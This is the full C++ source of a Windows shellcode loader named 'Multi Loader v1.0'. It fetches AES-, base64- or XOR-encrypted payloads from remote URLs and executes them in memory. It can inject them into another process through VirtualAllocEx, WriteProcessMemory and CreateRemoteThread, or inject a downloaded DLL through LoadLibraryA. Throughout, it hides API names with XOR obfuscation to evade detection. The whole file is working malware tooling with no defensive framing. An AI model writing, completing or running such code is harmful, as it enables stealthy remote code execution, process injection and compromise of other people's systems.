#define _CRT_SECURE_NO_WARNINGS
#define NOMINMAX
#define UNICODE
#define _UNICODE

#include <windows.h>
#include <wininet.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <vector>
#include <string>
#include <sstream>
#include <iostream>
#include <iomanip>
#include <tlhelp32.h>
#include <psapi.h>
#include <tchar.h>
#include <sddl.h>
#include <shlwapi.h>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "shlwapi.lib")
void ClearStdinBuffer() {
    int c;
    while ((c = getwc(stdin)) != WEOF && c != L'\n');
}

void xor_decode(char* data, size_t len, BYTE key) {
    for (size_t i = 0; i < len; ++i) data[i] ^= key;
}

std::wstring s2ws(const std::string& str) {
    int size_needed = MultiByteToWideChar(CP_UTF8, 0, str.c_str(), (int)str.size(), NULL, 0);
    std::wstring wstr(size_needed, 0);
    MultiByteToWideChar(CP_UTF8, 0, str.c_str(), (int)str.size(), &wstr[0], size_needed);
    return wstr;
}

std::vector<BYTE> ParseByteArray(const std::string& str) {
    std::vector<BYTE> bytes;
    std::stringstream ss(str);
    size_t openBrace = str.find('{');
    if (openBrace == std::string::npos) return bytes;
    std::string content = str.substr(openBrace + 1);
    ss.str(content); ss.clear();
    while (ss) {
        std::string hex;
        if (!(ss >> hex)) break;
        if (hex == "}" || hex == ";") break;
        if (!hex.empty() && hex.back() == ',') hex.pop_back();
        try {
            unsigned int val = std::stoul(hex, nullptr, 0);
            if (val > 0xFF) continue;
            bytes.push_back(static_cast<BYTE>(val));
        }
        catch (...) { continue; }
    }
    return bytes;
}

unsigned char* HexToBytes(const char* hex, size_t* out_len) {
    size_t len = strlen(hex);
    if (len % 2 != 0) return NULL;
    *out_len = len / 2;
    unsigned char* bytes = (unsigned char*)malloc(*out_len);
    if (!bytes) return NULL;
    for (size_t i = 0; i < *out_len; i++) {
        sscanf(hex + 2 * i, "%2hhx", &bytes[i]);
    }
    return bytes;
}

// اصلاح اصلی: const char* key
void XOR_Decrypt(unsigned char* data, size_t data_len, const char* key, size_t key_len) {
    for (size_t i = 0, j = 0; i < data_len; i++, j = (j + 1) % key_len) {
        data[i] ^= key[j];
    }
}
std::string Download_WinINet(const std::string& url) {
    std::string content;
    HINTERNET hSession = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hSession) return content;
    HINTERNET hFile = InternetOpenUrlA(hSession, url.c_str(), NULL, 0, INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hFile) { InternetCloseHandle(hSession); return content; }
    char buffer[8192];
    DWORD bytesRead;
    while (InternetReadFile(hFile, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
        content.append(buffer, bytesRead);
    }
    InternetCloseHandle(hFile);
    InternetCloseHandle(hSession);
    return content;
}

std::string Download_WinHTTP(const std::wstring& url) {
    URL_COMPONENTS urlComp = { sizeof(urlComp) };
    wchar_t hostName[256] = { 0 }, urlPath[1024] = { 0 };
    urlComp.lpszHostName = hostName; urlComp.dwHostNameLength = _countof(hostName);
    urlComp.lpszUrlPath = urlPath; urlComp.dwUrlPathLength = _countof(urlPath);
    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &urlComp)) return "";
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return "";
    HINTERNET hConnect = WinHttpConnect(hSession, hostName, urlComp.nPort, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return ""; }
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", urlPath, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
        urlComp.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return ""; }
    WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, NULL, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);
    std::string buffer;
    DWORD dwSize = 0;
    do {
        if (!WinHttpQueryDataAvailable(hRequest, &dwSize)) break;
        if (dwSize == 0) break;
        std::vector<char> temp(dwSize);
        DWORD dwDownloaded = 0;
        WinHttpReadData(hRequest, temp.data(), dwSize, &dwDownloaded);
        buffer.append(temp.data(), dwDownloaded);
    } while (dwSize > 0);
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return buffer;
}

BOOL GetProcessUser(HANDLE hProcess, TCHAR* username, DWORD size) {
    HANDLE hToken = NULL;
    PTOKEN_USER pTokenUser = NULL;
    DWORD dwSize = 0;
    SID_NAME_USE sidType;
    TCHAR domain[256] = { 0 };
    DWORD domainSize = 256;
    if (!OpenProcessToken(hProcess, TOKEN_QUERY, &hToken)) return FALSE;
    if (!GetTokenInformation(hToken, TokenUser, NULL, 0, &dwSize) && GetLastError() != ERROR_INSUFFICIENT_BUFFER) {
        CloseHandle(hToken); return FALSE;
    }
    pTokenUser = (PTOKEN_USER)HeapAlloc(GetProcessHeap(), 0, dwSize);
    if (!pTokenUser) { CloseHandle(hToken); return FALSE; }
    if (!GetTokenInformation(hToken, TokenUser, pTokenUser, dwSize, &dwSize)) {
        HeapFree(GetProcessHeap(), 0, pTokenUser);
        CloseHandle(hToken); return FALSE;
    }
    DWORD usernameSize = size;
    if (!LookupAccountSid(NULL, pTokenUser->User.Sid, username, &usernameSize, domain, &domainSize, &sidType)) {
        HeapFree(GetProcessHeap(), 0, pTokenUser);
        CloseHandle(hToken); return FALSE;
    }
    HeapFree(GetProcessHeap(), 0, pTokenUser);
    CloseHandle(hToken);
    return TRUE;
}

DWORD SelectRemotePID() {
    HMODULE hKernel = GetModuleHandleA("kernel32.dll");
    char enc_th32[] = { 'C' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'a' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'T' ^ 0xAA,'o' ^ 0xAA,'o' ^ 0xAA,'l' ^ 0xAA,'h' ^ 0xAA,'e' ^ 0xAA,'l' ^ 0xAA,'p' ^ 0xAA,'3' ^ 0xAA,'2' ^ 0xAA,'S' ^ 0xAA,'n' ^ 0xAA,'a' ^ 0xAA,'p' ^ 0xAA,'s' ^ 0xAA,'h' ^ 0xAA,'o' ^ 0xAA,'t' ^ 0xAA,0 };
    xor_decode(enc_th32, sizeof(enc_th32) - 1, 0xAA);
    auto pCreateToolhelp32Snapshot = (HANDLE(WINAPI*)(DWORD, DWORD))GetProcAddress(hKernel, enc_th32);
    SecureZeroMemory(enc_th32, sizeof(enc_th32));
    if (!pCreateToolhelp32Snapshot) return 0;
    HANDLE hSnap = pCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe32 = { sizeof(pe32) };
    wprintf(L"\n%-8s %-30s %-20s\n", L"PID", L"Process", L"User");
    wprintf(L"-------------------------------------------------------------------------------\n");
    if (Process32First(hSnap, &pe32)) {
        do {
            HANDLE hProc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe32.th32ProcessID);
            TCHAR user[128] = L"Unknown";
            if (hProc) {
                GetProcessUser(hProc, user, 128);
                CloseHandle(hProc);
            }
            wprintf(L"%-8lu %-30s %-20s\n", pe32.th32ProcessID, pe32.szExeFile, user);
        } while (Process32Next(hSnap, &pe32));
    }
    CloseHandle(hSnap);
    wprintf(L"\nTarget PID: ");
    DWORD pid = 0;
    if (wscanf(L"%lu", &pid) != 1) pid = 0;
    ClearStdinBuffer();
    return pid;
}
int ExecutePayload(BYTE* payload, DWORD payload_len, int technique, DWORD forced_pid) {
    HMODULE hKernel = GetModuleHandleA("kernel32.dll");

    char enc_va[] = { 'V' ^ 0xAA,'i' ^ 0xAA,'r' ^ 0xAA,'t' ^ 0xAA,'u' ^ 0xAA,'a' ^ 0xAA,'l' ^ 0xAA,'A' ^ 0xAA,'l' ^ 0xAA,'l' ^ 0xAA,'o' ^ 0xAA,'c' ^ 0xAA,0 };
    char enc_vf[] = { 'V' ^ 0xAA,'i' ^ 0xAA,'r' ^ 0xAA,'t' ^ 0xAA,'u' ^ 0xAA,'a' ^ 0xAA,'l' ^ 0xAA,'F' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'e' ^ 0xAA,0 };
    char enc_vp[] = { 'V' ^ 0xAA,'i' ^ 0xAA,'r' ^ 0xAA,'t' ^ 0xAA,'u' ^ 0xAA,'a' ^ 0xAA,'l' ^ 0xAA,'P' ^ 0xAA,'r' ^ 0xAA,'o' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'c' ^ 0xAA,'t' ^ 0xAA,0 };
    char enc_vaex[] = { 'V' ^ 0xAA,'i' ^ 0xAA,'r' ^ 0xAA,'t' ^ 0xAA,'u' ^ 0xAA,'a' ^ 0xAA,'l' ^ 0xAA,'A' ^ 0xAA,'l' ^ 0xAA,'l' ^ 0xAA,'o' ^ 0xAA,'c' ^ 0xAA,'E' ^ 0xAA,'x' ^ 0xAA,0 };
    char enc_vpex[] = { 'V' ^ 0xAA,'i' ^ 0xAA,'r' ^ 0xAA,'t' ^ 0xAA,'u' ^ 0xAA,'a' ^ 0xAA,'l' ^ 0xAA,'P' ^ 0xAA,'r' ^ 0xAA,'o' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'c' ^ 0xAA,'t' ^ 0xAA,'E' ^ 0xAA,'x' ^ 0xAA,0 };
    char enc_vfex[] = { 'V' ^ 0xAA,'i' ^ 0xAA,'r' ^ 0xAA,'t' ^ 0xAA,'u' ^ 0xAA,'a' ^ 0xAA,'l' ^ 0xAA,'F' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'e' ^ 0xAA,'E' ^ 0xAA,'x' ^ 0xAA,0 };
    char enc_ct[] = { 'C' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'a' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'T' ^ 0xAA,'h' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'a' ^ 0xAA,'d' ^ 0xAA,0 };
    char enc_crt[] = { 'C' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'a' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'R' ^ 0xAA,'e' ^ 0xAA,'m' ^ 0xAA,'o' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'T' ^ 0xAA,'h' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'a' ^ 0xAA,'d' ^ 0xAA,0 };

    xor_decode(enc_va, sizeof(enc_va) - 1, 0xAA);
    xor_decode(enc_vf, sizeof(enc_vf) - 1, 0xAA);
    xor_decode(enc_vp, sizeof(enc_vp) - 1, 0xAA);
    xor_decode(enc_vaex, sizeof(enc_vaex) - 1, 0xAA);
    xor_decode(enc_vpex, sizeof(enc_vpex) - 1, 0xAA);
    xor_decode(enc_vfex, sizeof(enc_vfex) - 1, 0xAA);
    xor_decode(enc_ct, sizeof(enc_ct) - 1, 0xAA);
    xor_decode(enc_crt, sizeof(enc_crt) - 1, 0xAA);

    auto pVirtualAlloc = (LPVOID(WINAPI*)(LPVOID, SIZE_T, DWORD, DWORD))GetProcAddress(hKernel, enc_va);
    auto pVirtualFree = (void(WINAPI*)(LPVOID, SIZE_T, DWORD))GetProcAddress(hKernel, enc_vf);
    auto pVirtualProtect = (BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))GetProcAddress(hKernel, enc_vp);
    auto pVirtualAllocEx = (LPVOID(WINAPI*)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD))GetProcAddress(hKernel, enc_vaex);
    auto pVirtualProtectEx = (BOOL(WINAPI*)(HANDLE, LPVOID, SIZE_T, DWORD, PDWORD))GetProcAddress(hKernel, enc_vpex);
    auto pVirtualFreeEx = (void(WINAPI*)(HANDLE, LPVOID, SIZE_T, DWORD))GetProcAddress(hKernel, enc_vfex);
    auto pCreateThread = (HANDLE(WINAPI*)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD))GetProcAddress(hKernel, enc_ct);
    auto pCreateRemoteThread = (HANDLE(WINAPI*)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD))GetProcAddress(hKernel, enc_crt);

    SecureZeroMemory(enc_va, sizeof(enc_va)); SecureZeroMemory(enc_vf, sizeof(enc_vf));
    SecureZeroMemory(enc_vp, sizeof(enc_vp)); SecureZeroMemory(enc_vaex, sizeof(enc_vaex));
    SecureZeroMemory(enc_vpex, sizeof(enc_vpex)); SecureZeroMemory(enc_vfex, sizeof(enc_vfex));
    SecureZeroMemory(enc_ct, sizeof(enc_ct)); SecureZeroMemory(enc_crt, sizeof(enc_crt));

    if (technique == 1) { // Self
        LPVOID mem = pVirtualAlloc(NULL, payload_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!mem) return -1;
        memcpy(mem, payload, payload_len);
        DWORD old;
        pVirtualProtect(mem, payload_len, PAGE_EXECUTE_READ, &old);
        HANDLE hThread = pCreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
        if (hThread) { WaitForSingleObject(hThread, INFINITE); CloseHandle(hThread); }
        SecureZeroMemory(mem, payload_len);
        pVirtualFree(mem, 0, MEM_RELEASE);
        wprintf(L"[+] Self injection done\n");
    }
    else { // Remote
        DWORD pid = forced_pid ? forced_pid : SelectRemotePID();
        if (!pid) return -1;
        HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProc) { wprintf(L"[-] OpenProcess failed: %lu\n", GetLastError()); return -1; }
        LPVOID rmem = pVirtualAllocEx(hProc, NULL, payload_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!rmem) { CloseHandle(hProc); return -1; }
        WriteProcessMemory(hProc, rmem, payload, payload_len, NULL);
        DWORD old;
        pVirtualProtectEx(hProc, rmem, payload_len, PAGE_EXECUTE_READ, &old);
        HANDLE hThread = pCreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)rmem, NULL, 0, NULL);
        if (hThread) {
            WaitForSingleObject(hThread, INFINITE);
            CloseHandle(hThread);
            wprintf(L"[+] Remote injection done (PID: %lu)\n", pid);
        }
        pVirtualFreeEx(hProc, rmem, 0, MEM_RELEASE);
        CloseHandle(hProc);
    }
    return 0;
}
int DLL_Section(int argc, wchar_t* argv[], int technique, DWORD forced_pid) {
    std::string dll_path;
    bool from_url = false;

    for (int i = 1; i < argc; i++) {
        if (_wcsicmp(argv[i], L"--dll-path") == 0 && i + 1 < argc)
            dll_path = std::string(argv[i + 1], argv[i + 1] + wcslen(argv[i + 1]));
        if (_wcsicmp(argv[i], L"--dll-url") == 0 && i + 1 < argc) {
            dll_path = std::string(argv[i + 1], argv[i + 1] + wcslen(argv[i + 1]));
            from_url = true;
        }
    }

    if (dll_path.empty()) {
        wchar_t buf[1024];
        wprintf(L"1. Local path   2. Download from URL\n> ");
        int c; wscanf(L"%d", &c); ClearStdinBuffer();
        from_url = (c == 2);
        wprintf(from_url ? L"DLL URL: " : L"Local DLL path: ");
        fgetws(buf, 1024, stdin);
        buf[wcscspn(buf, L"\r\n")] = 0;
        dll_path = std::string(buf, buf + wcslen(buf));
    }

    if (from_url) {
        wprintf(L"[+] Downloading DLL...\n");
        std::string data = Download_WinINet(dll_path);
        if (data.empty()) { wprintf(L"[-] Download failed\n"); return -1; }
        wchar_t temp[MAX_PATH];
        GetTempPathW(MAX_PATH, temp);
        GetTempFileNameW(temp, L"dll", 0, temp);
        HANDLE h = CreateFileW(temp, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        DWORD wr; WriteFile(h, data.c_str(), (DWORD)data.size(), &wr, NULL); CloseHandle(h);
        dll_path = std::string(temp, temp + wcslen(temp));
        wprintf(L"[+] Saved to: %hs\n", dll_path.c_str());
    }

    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    char enc_op[] = { 'O' ^ 0xAA,'p' ^ 0xAA,'e' ^ 0xAA,'n' ^ 0xAA,'P' ^ 0xAA,'r' ^ 0xAA,'o' ^ 0xAA,'c' ^ 0xAA,'e' ^ 0xAA,'s' ^ 0xAA,'s' ^ 0xAA,0 };
    char enc_vae[] = { 'V' ^ 0xAA,'i' ^ 0xAA,'r' ^ 0xAA,'t' ^ 0xAA,'u' ^ 0xAA,'a' ^ 0xAA,'l' ^ 0xAA,'A' ^ 0xAA,'l' ^ 0xAA,'l' ^ 0xAA,'o' ^ 0xAA,'c' ^ 0xAA,'E' ^ 0xAA,'x' ^ 0xAA,0 };
    char enc_wpm[] = { 'W' ^ 0xAA,'r' ^ 0xAA,'i' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'P' ^ 0xAA,'r' ^ 0xAA,'o' ^ 0xAA,'c' ^ 0xAA,'e' ^ 0xAA,'s' ^ 0xAA,'s' ^ 0xAA,'M' ^ 0xAA,'e' ^ 0xAA,'m' ^ 0xAA,'o' ^ 0xAA,'r' ^ 0xAA,'y' ^ 0xAA,0 };
    char enc_crt[] = { 'C' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'a' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'R' ^ 0xAA,'e' ^ 0xAA,'m' ^ 0xAA,'o' ^ 0xAA,'t' ^ 0xAA,'e' ^ 0xAA,'T' ^ 0xAA,'h' ^ 0xAA,'r' ^ 0xAA,'e' ^ 0xAA,'a' ^ 0xAA,'d' ^ 0xAA,0 };
    char enc_ll[] = { 'L' ^ 0xAA,'o' ^ 0xAA,'a' ^ 0xAA,'d' ^ 0xAA,'L' ^ 0xAA,'i' ^ 0xAA,'b' ^ 0xAA,'r' ^ 0xAA,'a' ^ 0xAA,'r' ^ 0xAA,'y' ^ 0xAA,'A' ^ 0xAA,0 };

    xor_decode(enc_op, sizeof(enc_op) - 1, 0xAA);
    xor_decode(enc_vae, sizeof(enc_vae) - 1, 0xAA);
    xor_decode(enc_wpm, sizeof(enc_wpm) - 1, 0xAA);
    xor_decode(enc_crt, sizeof(enc_crt) - 1, 0xAA);
    xor_decode(enc_ll, sizeof(enc_ll) - 1, 0xAA);

    auto OpenProcess = (HANDLE(WINAPI*)(DWORD, BOOL, DWORD))GetProcAddress(k32, enc_op);
    auto VirtualAllocEx = (LPVOID(WINAPI*)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD))GetProcAddress(k32, enc_vae);
    auto WriteProcessMemory = (BOOL(WINAPI*)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*))GetProcAddress(k32, enc_wpm);
    auto CreateRemoteThread = (HANDLE(WINAPI*)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD))GetProcAddress(k32, enc_crt);
    auto LoadLibraryA = (LPVOID)GetProcAddress(k32, enc_ll);

    SecureZeroMemory(enc_op, sizeof(enc_op)); SecureZeroMemory(enc_vae, sizeof(enc_vae));
    SecureZeroMemory(enc_wpm, sizeof(enc_wpm)); SecureZeroMemory(enc_crt, sizeof(enc_crt));
    SecureZeroMemory(enc_ll, sizeof(enc_ll));

    DWORD pid = forced_pid ? forced_pid : SelectRemotePID();
    if (!pid) return -1;

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) { wprintf(L"[-] OpenProcess failed: %lu\n", GetLastError()); return -1; }

    size_t len = dll_path.size() + 1;
    LPVOID mem = VirtualAllocEx(hProc, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    WriteProcessMemory(hProc, mem, dll_path.c_str(), len, NULL);

    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)LoadLibraryA, mem, 0, NULL);
    if (hThread) {
        WaitForSingleObject(hThread, INFINITE);
        CloseHandle(hThread);
        wprintf(L"[+] DLL injected (PID: %lu)\n", pid);
    }
    else {
        wprintf(L"[-] CreateRemoteThread failed: %lu\n", GetLastError());
    }
    CloseHandle(hProc);
    return 0;
}
int AES_Section(int argc, wchar_t* argv[], int technique, DWORD forced_pid) {
    std::string key_url, payload_url;
    for (int i = 1; i < argc; i += 2) {
        if (_wcsicmp(argv[i], L"--aes-key") == 0 && i + 1 < argc) key_url = std::string(argv[i + 1], argv[i + 1] + wcslen(argv[i + 1]));
        if (_wcsicmp(argv[i], L"--aes-payload") == 0 && i + 1 < argc) payload_url = std::string(argv[i + 1], argv[i + 1] + wcslen(argv[i + 1]));
    }
    if (key_url.empty() || payload_url.empty()) {
        wchar_t buf[1024];
        wprintf(L"AES Key URL: "); fgetws(buf, 1024, stdin); buf[wcscspn(buf, L"\r\n")] = 0; key_url = std::string(buf, buf + wcslen(buf));
        wprintf(L"AES Payload URL: "); fgetws(buf, 1024, stdin); buf[wcscspn(buf, L"\r\n")] = 0; payload_url = std::string(buf, buf + wcslen(buf));
    }

    std::string key_data = Download_WinINet(key_url);
    std::string payload_data = Download_WinINet(payload_url);
    if (key_data.empty() || payload_data.empty()) { wprintf(L"[-] Download failed\n"); return -1; }

    auto key_bytes = ParseByteArray(key_data);
    auto payload_bytes = ParseByteArray(payload_data);
    if (key_bytes.size() != 16 || payload_bytes.empty()) { wprintf(L"[-] Invalid key/payload\n"); return -1; }

    HCRYPTPROV hProv = 0; HCRYPTHASH hHash = 0; HCRYPTKEY hKey = 0;
    LPVOID mem = VirtualAlloc(NULL, payload_bytes.size(), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    memcpy(mem, payload_bytes.data(), payload_bytes.size());
    DWORD len = (DWORD)payload_bytes.size();

    CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT);
    CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash);
    CryptHashData(hHash, key_bytes.data(), 16, 0);
    CryptDeriveKey(hProv, CALG_AES_256, hHash, 0, &hKey);
    CryptDecrypt(hKey, 0, FALSE, 0, (BYTE*)mem, &len);

    int result = ExecutePayload((BYTE*)mem, len, technique, forced_pid);

    CryptDestroyKey(hKey); CryptDestroyHash(hHash); CryptReleaseContext(hProv, 0);
    SecureZeroMemory(mem, len); VirtualFree(mem, 0, MEM_RELEASE);
    return result;
}

int Base64_Section(int argc, wchar_t* argv[], int technique, DWORD forced_pid) {
    std::wstring url;
    for (int i = 1; i < argc; i += 2) {
        if (_wcsicmp(argv[i], L"--base64-payload") == 0 && i + 1 < argc) url = argv[i + 1];
    }
    if (url.empty()) {
        wchar_t buf[1024];
        wprintf(L"Base64 Payload URL: "); fgetws(buf, 1024, stdin); buf[wcscspn(buf, L"\r\n")] = 0; url = buf;
    }
    std::string data = Download_WinHTTP(url);
    if (data.empty()) { wprintf(L"[-] Download failed\n"); return -1; }
    DWORD len = 0;
    CryptStringToBinaryA(data.c_str(), 0, CRYPT_STRING_BASE64, NULL, &len, NULL, NULL);
    std::vector<BYTE> decoded(len);
    CryptStringToBinaryA(data.c_str(), 0, CRYPT_STRING_BASE64, decoded.data(), &len, NULL, NULL);
    int result = ExecutePayload(decoded.data(), len, technique, forced_pid);
    SecureZeroMemory(decoded.data(), decoded.size());
    return result;
}

int XOR_Section(int argc, wchar_t* argv[], int technique, DWORD forced_pid) {
    char key_url[1024] = { 0 }, payload_url[1024] = { 0 };

    for (int i = 1; i < argc; i += 2) {
        if (_wcsicmp(argv[i], L"--xor-key") == 0 && i + 1 < argc)
            wcstombs(key_url, argv[i + 1], 1023);
        if (_wcsicmp(argv[i], L"--xor-payload") == 0 && i + 1 < argc)
            wcstombs(payload_url, argv[i + 1], 1023);
    }

    if (!key_url[0] || !payload_url[0]) {
        wchar_t buf[1024];
        wprintf(L"XOR Payload URL (hex): ");
        fgetws(buf, 1024, stdin); buf[wcscspn(buf, L"\r\n")] = 0;
        wcstombs(payload_url, buf, 1023);

        wprintf(L"XOR Key URL: ");
        fgetws(buf, 1024, stdin); buf[wcscspn(buf, L"\r\n")] = 0;
        wcstombs(key_url, buf, 1023);
    }

    std::string payload_hex = Download_WinINet(payload_url);
    std::string key_str = Download_WinINet(key_url);

    if (payload_hex.empty() || key_str.empty()) {
        wprintf(L"[-] Download failed\n");
        return -1;
    }

    size_t calc_len = 0;
    unsigned char* payload = HexToBytes(payload_hex.c_str(), &calc_len);
    if (!payload) {
        wprintf(L"[-] Hex conversion failed\n");
        return -1;
    }

    XOR_Decrypt(payload, calc_len, key_str.c_str(), key_str.size());

    int result = ExecutePayload(payload, (DWORD)calc_len, technique, forced_pid);

    SecureZeroMemory(payload, calc_len);
    free(payload);
    return result;
}
int wmain(int argc, wchar_t* argv[]) {
    if (argc > 1 && (_wcsicmp(argv[1], L"-h") == 0 || _wcsicmp(argv[1], L"--help") == 0)) {
        wprintf(L"Multi Loader v1.0\n");
        wprintf(L"  --aes-key + --aes-payload\n");
        wprintf(L"  --base64-payload <url>\n");
        wprintf(L"  --xor-key + --xor-payload\n");
        wprintf(L"  --dll-path <path> | --dll-url <url>\n");
        wprintf(L"  --technique 1|2   --pid <N>\n");
        return 0;
    }

    bool has_aes = false, has_b64 = false, has_xor = false, has_dll = false;
    int technique = 1;
    DWORD pid = 0;

    for (int i = 1; i < argc; i++) {
        if (_wcsicmp(argv[i], L"--aes-key") == 0 || _wcsicmp(argv[i], L"--aes-payload") == 0) has_aes = true;
        if (_wcsicmp(argv[i], L"--base64-payload") == 0) has_b64 = true;
        if (_wcsicmp(argv[i], L"--xor-key") == 0 || _wcsicmp(argv[i], L"--xor-payload") == 0) has_xor = true;
        if (_wcsicmp(argv[i], L"--dll-path") == 0 || _wcsicmp(argv[i], L"--dll-url") == 0) has_dll = true;
        if (_wcsicmp(argv[i], L"--technique") == 0 && i + 1 < argc) technique = _wtoi(argv[i + 1]);
        if (_wcsicmp(argv[i], L"--pid") == 0 && i + 1 < argc) pid = _wtoi(argv[i + 1]);
    }

    int mode = 0;
    if (has_aes) mode = 1;
    else if (has_b64) mode = 2;
    else if (has_xor) mode = 3;
    else if (has_dll) mode = 4;
    else {
        wprintf(L"1. AES   2. Base64   3. XOR   4. DLL Injection\n> ");
        wscanf(L"%d", &mode); ClearStdinBuffer();
    }

    switch (mode) {
    case 1: return AES_Section(argc, argv, technique, pid);
    case 2: return Base64_Section(argc, argv, technique, pid);
    case 3: return XOR_Section(argc, argv, technique, pid);
    case 4: return DLL_Section(argc, argv, technique, pid);
    default: wprintf(L"[-] Invalid mode\n"); return 1;
    }
}
